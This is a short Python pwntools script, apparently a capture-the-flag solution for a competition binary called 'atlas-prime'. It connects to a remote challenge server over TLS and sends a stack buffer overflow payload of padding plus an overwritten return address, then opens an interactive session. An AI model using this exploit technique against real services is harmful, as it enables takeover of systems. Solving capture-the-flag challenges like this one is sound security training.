from pwn import *

context.log_level = "debug"
pr = remote("skillsusa.cybr.club", 443, ssl=True, sni="atlas-prime")

#pr = process('./atlas-prime')
context.binary = elf = ELF('./atlas-prime')

pr.recvline()
pr.recvline()
pr.recvline()

payload = b'A' * (0x2008)
payload += p64(0x00000000004011d7)
pr.sendline(payload)

pr.interactive()

